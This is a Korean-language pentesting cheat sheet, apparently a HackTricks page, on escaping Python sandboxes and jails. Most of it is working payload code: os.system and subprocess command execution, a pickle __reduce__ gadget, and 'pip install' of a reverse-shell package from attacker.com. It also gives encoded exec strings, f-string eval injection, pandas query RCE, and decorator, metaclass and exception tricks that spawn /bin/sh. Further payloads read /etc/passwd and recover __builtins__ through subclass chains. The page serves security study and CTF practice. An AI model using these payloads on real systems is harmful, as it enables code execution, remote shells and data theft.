# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>파이썬 샌드박스 우회하기

{{#include ../../../banners/hacktricks-training.md}}

파이썬 샌드박스 보호 기능을 우회하고 임의의 명령을 실행하는 몇 가지 방법입니다.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>명령 실행 라이브러리

먼저, 이미 가져온 라이브러리로 코드를 직접 실행할 수 있는지, 아니면 다음 라이브러리 중 하나를 가져올 수 있는지 확인해야 합니다:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

_**open**_ 및 _**read**_ 함수는 파이썬 샌드박스 안에서 **파일을 읽고** **코드를 작성하는** 데 유용합니다 이 코드를 **실행**해 샌드박스를 **우회**할 수 있습니다.

> [!CAUTION] > **Python2 input()** 함수는 프로그램이 충돌하기 전에 파이썬 코드를 실행할 수 있습니다.

파이썬은 **현재 디렉터리에서 먼저 라이브러리를 불러옵니다** (다음 명령으로 파이썬이 모듈을 불러오는 위치를 출력할 수 있습니다): `python3 -c 'import sys; print(sys.path)'`

![파이썬 샌드박스 우회하기 - 명령 실행 라이브러리: 파이썬은 현재 디렉터리에서 먼저 라이브러리를 불러옵니다(다음 명령으로 파이썬이 모듈을 불러오는 위치를 출력할 수 있습니다...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>기본 설치된 파이썬 패키지로 pickle 샌드박스 우회하기

### <span class="translation-source-anchor" id="default-packages"></span>기본 패키지

**사전 설치된 패키지 목록**은 여기에서 확인할 수 있습니다: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
pickle을 사용하면 시스템에 설치된 **임의의 라이브러리를 가져오도록** 파이썬 환경을 만들 수 있다는 점에 유의하세요.\
예를 들어, 다음 pickle은 로드될 때 pip 라이브러리를 가져옵니다:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

pickle의 작동 방식에 관한 자세한 내용은 여기에서 확인하세요: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Pip 패키지

**@isHaacK**가 공유한 트릭

`pip` 또는 `pip.main()`에 접근할 수 있다면 임의의 패키지를 설치하고 다음을 호출해 리버스 셸을 얻을 수 있습니다:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

리버스 셸을 만드는 패키지는 여기에서 다운로드할 수 있습니다. 사용하기 전에 **압축을 풀고 `setup.py`를 수정한 다음 리버스 셸에 사용할 IP 주소를 입력해야 합니다**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> 이 패키지의 이름은 `Reverse`입니다. 다만 리버스 셸을 종료하면 나머지 설치 과정이 실패하도록 특별히 만들어졌으므로, 종료할 때 서버에 **파이썬 패키지가 추가로 설치된 채 남지 않습니다** .

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>파이썬 식 평가 프로브

입력이 파이썬 식으로 평가되는 것처럼 보일 때 `str()`을 무해하게 호출하면 결과가 그대로 반사되는 것이 아니라 실행되는지 확인하는 데 도움이 됩니다. 삽입되는 위치에 맞게 따옴표를 조정하세요:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

이 프로브만으로 임의의 문장이나 운영 체제 명령을 실행할 수 있다고 단정하지 마세요. 해당 입력 지점은 제한된 식 언어만 허용할 수 있습니다.

관련 웹 진입점: [서버 측 템플릿 인젝션](../../../pentesting-web/ssti-server-side-template-injection/README.md) 및 [역직렬화](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>파이썬 코드 평가하기

> [!WARNING]
> exec는 여러 줄 문자열과 ";"을 허용하지만 eval은 허용하지 않는다는 점에 유의하세요(왈러스 연산자 확인).

특정 문자가 금지되어 있다면 **16진수/8진수/B64** 표현을 사용해 제한을 **우회**할 수 있습니다:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>f-string 재평가 취약점

흔히 발생하는 또 다른 버그는 **공격자가 제어하는 데이터를 문자열에 삽입한 뒤 그 문자열을 f-string으로 평가하는 것**입니다. 이는 Jinja/SSTI가 **아닙니다** . 두 번째 평가 단계에서 Python 인터프리터 자체가 `{...}` 안에 들어간 모든 것을 실행합니다:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

중괄호, 따옴표, 점, 밑줄, 괄호가 허용된다면 다음과 같은 페이로드로 대개 명령을 실행할 수 있습니다:

```python
{__import__("os").popen("id").read()}
```

공백이나 셸 메타문자가 필터링된다면 명령을 Base64로 인코딩하고 표현식 안에서 디코딩하세요:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

유용한 취약점 탐색 패턴:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- 사용자 데이터를 사용해 템플릿을 구성한 뒤 재구성된 문자열에 `eval`, `exec` 또는 `compile`을 호출하는 코드
- 정규식으로 문자를 검증하면서도 `{}`와 따옴표는 허용하는 XML/JSON 처리기

취약한 코드가 `request.data`에서 원시 XML/바이트를 파싱하는 Flask 엔드포인트 뒤에 있다면, `curl -d`의 기본값이 `application/x-www-form-urlencoded`이므로 `request.data`가 비어 있을 수 있다는 점을 기억하세요. 대신 **폼이 아닌** 콘텐츠 유형을 사용하세요:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>파이썬 코드 평가를 허용하는 다른 라이브러리

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

PDF 생성기의 실제 샌드박스 평가기 탈출 사례도 참고하세요:

- ReportLab/xhtml2pdf 삼중 대괄호 [[[...]]] 표현식 평가 → RCE (CVE-2023-33733). 평가된 속성(예: 글꼴 색상)을 통해 rl_safe_eval을 악용하여 function.__globals__ 및 os.system에 접근하고, 렌더링을 안정적으로 유지하기 위해 유효한 값을 반환합니다.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>연산자와 간단한 기법

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>암묵적 속성 읽기로서의 구조적 패턴 매칭

Python 3.10 이상에서는 클래스 패턴이 먼저 `isinstance(subject, Class)`를 확인합니다. 위치 패턴의 경우 Python은 `Class.__match_args__`를 통해 위치 인수를 매핑하고 내부적으로 subject에서 해당 속성을 읽습니다.<sup>[[18]](#references)</sup>

`ast.Attribute` 읽기나 `getattr()` 호출만 거부하는 AST 필터는 이 `ast.MatchClass` 경로를 놓칠 수 있습니다. 이를 위해서는 `match/case`가 허용되어야 하고 `__match_args__`를 변경할 수 있는 일치 클래스가 필요합니다. 검사 대상 객체가 동일한 제한을 적용하는 프록시로 감싸져 있다면 이는 우회 방법이 아닙니다.<sup>[[17]](#references)</sup>

예를 들어, 노출된 내장 함수에 `__build_class__`가 없어도 `namedtuple()`로 변경 가능한 클래스를 제공할 수 있습니다. 리터럴 dunder 문자열이 필터링된다면 실행 시점에 이름을 구성하세요. 아래 패턴은 제출한 속성 구문을 통해 읽지 않고도 `__reduce_ex__`를 가져옵니다. 보고된 샌드박스에서는 프로토콜 4를 사용했을 때 재구성 레시피의 첫 번째 요소로 실제 Python 함수인 `copyreg.__newobj__`가 반환되었습니다.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

두 번째 클래스 패턴은 `__globals__`를 읽기 전에 해당 실제 함수와 일치해야 합니다. 보고된 `_safe_type()` 대체 함수는 `type(lambda: None)`에 대해 **변경 가능한 함수형 프록시**를 반환했지만, 이 프록시는 함수 인스턴스 검사에는 통과했습니다. 이러한 안전하지 않은 프록시 동작이 있어야만 다음 코드가 원래의 `__builtins__` 사전과 그 안의 `__import__` 항목을 드러낼 수 있습니다. 실제 불변 함수형은 이런 방식으로 수정할 수 없습니다. 이후의 가져오기 및 명령 실행 원시 기능은 [builtins 복구](#builtins)를 참조하세요.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>인코딩(UTF-7)을 통한 보호 우회

[**이 글**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)에서는 UFT-7을 사용해 겉보기에는 샌드박스인 환경 내부에서 임의의 파이썬 코드를 불러와 실행합니다.<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

`raw_unicode_escape` 및 `unicode_escape`와 같은 다른 인코딩을 사용해 우회하는 것도 가능합니다.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>호출 없이 파이썬 실행하기

**호출을 허용하지 않는** 파이썬 감옥 안에 있더라도 **임의의 함수와 코드** , **명령**을 실행할 방법은 여전히 있습니다.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>[데코레이터](https://docs.python.org/3/glossary.html#term-decorator)를 이용한 RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>객체 생성과 오버로딩을 이용한 RCE

**클래스를 선언**하고 해당 클래스의 **객체를 생성**할 수 있다면, **여러 메서드를 작성하거나 덮어써서** **직접 호출할 필요** **없이** **트리거되는** .

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>사용자 정의 클래스를 이용한 RCE

일부 **클래스 메서드**를 수정하면(_기존 클래스 메서드를 덮어쓰거나 새 클래스를 만들어_) 직접 호출하지 않고도 **임의의 코드를 실행**하도록 **트리거**할 수 있습니다.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>[메타클래스](https://docs.python.org/3/reference/datamodel.html#metaclasses)를 이용한 객체 생성

메타클래스를 사용하면 대상 클래스를 메타클래스로 하는 새 클래스를 만들어, 생성자를 직접 호출하지 않고도 **클래스의 인스턴스를 만들 수 있다**는 점이 핵심입니다.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>예외를 이용한 객체 생성

**예외가 트리거되면** 생성자를 직접 호출하지 않아도 **Exception**의 객체가 **생성됩니다** (다음에서 가져온 기법: [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>추가 RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>builtins의 help 및 license로 파일 읽기

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>내장 함수

- [**파이썬 2의 내장 함수**](https://docs.python.org/2/library/functions.html)
- [**파이썬 3의 내장 함수**](https://docs.python.org/3/library/functions.html)

**`__builtins__`** 객체에 접근할 수 있다면 라이브러리를 가져올 수 있습니다(마지막 섹션에 나온 다른 문자열 표현을 여기서 사용할 수도 있다는 점에 유의하세요).

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>내장 기능 없음

`__builtins__`가 없으면 어떤 것도 가져올 수 없고 파일을 읽거나 쓸 수도 없습니다. **모든 전역 함수** (예: `open`, `import`, `print`...)가 **로드되지 않기** 때문입니다.\
하지만 **기본적으로 Python은 많은 모듈을 메모리에 가져옵니다**. 이러한 모듈은 무해해 보일 수 있지만, 그중 일부는 **위험한 기능도 내부로 가져오므로** 이를 통해 **임의 코드 실행**까지 할 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

다음 예시에서는 로드된 이 "**무해한**" 모듈을 **악용해** 내부의 **위험한** **기능에** **접근하는** 방법을 살펴볼 수 있습니다.

**Python 2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### <span class="translation-source-anchor" id="python3"></span>Python 3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**아래에는 더 큰 함수가 있습니다**](#recursive-search-of-builtins-globals). 이를 통해 **내장 기능**을 찾을 수 있는 수십, **수백** 개의 **위치를** 찾을 수 있습니다.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python 2 및 Python 3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>내장 기능 페이로드

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>전역 및 지역 변수

**`globals`** 와 **`locals`** 를 확인하면 무엇에 접근할 수 있는지 알아보는 데 도움이 됩니다.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**아래에는 더 큰 함수가 있습니다**](#recursive-search-of-builtins-globals). 이를 통해 **전역 변수**를 찾을 수 있는 수십, **수백** 개의 **위치를** 찾을 수 있습니다.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>임의 코드 실행 탐색

여기서는 **로드된 더 위험한 기능을** 쉽게 찾아내고 더 신뢰할 수 있는 익스플로잇을 제안하는 방법을 설명하겠습니다.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>우회 기법으로 하위 클래스에 접근하기

이 기법에서 가장 민감한 부분 중 하나는 **기반 클래스의 하위 클래스에 접근하는** 것입니다. 앞선 예시에서는 `''.__class__.__base__.__subclasses__()`를 사용했지만, **다른 방법도** 있습니다:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
(''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(132)|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen'))('cat+flag.txt').read()
